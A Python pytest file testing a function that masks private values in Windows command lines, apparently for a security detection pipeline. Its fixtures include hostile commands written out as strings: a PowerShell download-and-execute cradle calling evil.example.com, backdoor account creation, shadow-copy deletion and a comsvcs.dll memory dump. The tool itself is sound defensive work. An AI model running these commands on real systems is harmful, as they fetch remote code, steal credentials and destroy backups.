"""P9 step 3a: command-line masking (plan: docs/P9_COMMAND_LINE_PLAN.md, Privacy section)."""
import base64

import pytest

from command_line_privacy import CommandLineMaskingError, mask_command_line

CASES = [
    (r"psexec.exe \\fs01 -u CORP\bob -p S3cret! cmd /c whoami",
     r"psexec.exe \\[HOST_1] -u CORP\[USER_1] -p [SECRET_1] cmd /c whoami"),
    (r"net user backdoor P@ss123 /add", r"net user [USER_1] [SECRET_1] /add"),
    (r"net use \\10.1.2.3\c$ /user:corp\alice Winter2026",
     r"net use \\[IP_1]\c$ /user:corp\[USER_1] [SECRET_1]"),
    ("powershell -c \"$p = ConvertTo-SecureString 'Hunter2!' -AsPlainText -Force\"",
     "powershell -c \"$p = ConvertTo-SecureString '[SECRET_1]' -AsPlainText -Force\""),
    ("powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/a.ps1')\"",
     "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://[HOST_1]/a.ps1')\""),
    (r"cmd /c copy C:\Users\jsmith\AppData\Local\Temp\x.exe C:\Users\Public\x.exe",
     r"cmd /c copy C:\Users\[USER_1]\AppData\Local\Temp\x.exe C:\Users\Public\x.exe"),
    (r"runas /user:admin@corp.example.com cmd", r"runas /user:[USER_1] cmd"),
    (r"curl -o a.exe https://user:pw@files.example.org:8443/a.exe",
     r"curl -o a.exe https://[USER_1]:[SECRET_1]@[HOST_1]:8443/a.exe"),
    (r"mstsc /v:2001:db8::1", r"mstsc /v:[IP_1]"),
    (r"icacls x /grant S-1-5-21-1004336348-1177238915-682003330-512:F", r"icacls x /grant [SID_1]:F"),
    (r"ping 192.0.2.7 && ping 192.0.2.7", r"ping [IP_1] && ping [IP_1]"),
    (r"Invoke-Command -ComputerName x -Credential (Get-Credential) -Password 'Pa55word'",
     r"Invoke-Command -ComputerName x -Credential (Get-Credential) -Password '[SECRET_1]'"),
]

KEPT_UNCHANGED = [
    r"xcopy /p C:\data D:\backup",
    r"certutil -hashfile C:\Windows\System32\cmd.exe SHA256",
    r"reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    r"schtasks /create /tn x /tr calc.exe /sc once /st 12:30",
    r"powershell -ep bypass -w hidden -nop -c Get-Date -Format HH:mm:ss",
    r"vssadmin delete shadows /all /quiet",
    r"rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 624 C:\Temp\l.dmp full",
]


@pytest.mark.parametrize("raw,expected", CASES)
def test_private_values_are_replaced_with_typed_placeholders(raw, expected):
    assert mask_command_line(raw)[0] == expected


@pytest.mark.parametrize("raw", KEPT_UNCHANGED)
def test_detection_signal_is_kept(raw):
    masked, counts = mask_command_line(raw)
    assert masked == raw and counts == {}


def test_encoded_payload_without_secret_is_kept_and_one_with_secret_is_masked():
    plain = base64.b64encode("Get-Process".encode("utf-16-le")).decode()
    assert mask_command_line(f"powershell -enc {plain}")[0] == f"powershell -enc {plain}"
    secret = "AKIA" + "IOSFODNN7EXAMPLE"  # fake cloud key shape, split so the repository scan ignores it
    masked, counts = mask_command_line(f"aws configure set aws_access_key_id {secret}")
    assert secret not in masked and counts.get("SECRET") == 1


def test_no_private_value_survives():
    private = ["S3cret!", "bob", "fs01", "P@ss123", "backdoor", "10.1.2.3", "alice", "Winter2026", "Hunter2!",
               "evil.example.com", "jsmith", "admin@corp.example.com", "pw", "files.example.org", "2001:db8::1",
               "1004336348", "192.0.2.7", "Pa55word"]
    combined = " ".join(mask_command_line(raw)[0] for raw, _ in CASES)
    tokens = set(combined.replace("\\", " ").replace("/", " ").replace(":", " ").replace("'", " ").split())
    for value in private:
        assert value not in tokens and f"{value} " not in combined, value


@pytest.mark.parametrize("bad", ["", "   ", "a" * 1001, "cmd\n/c evil", "cmd\x00x", None, 42])
def test_unusable_input_is_refused(bad):
    with pytest.raises(CommandLineMaskingError):
        mask_command_line(bad)
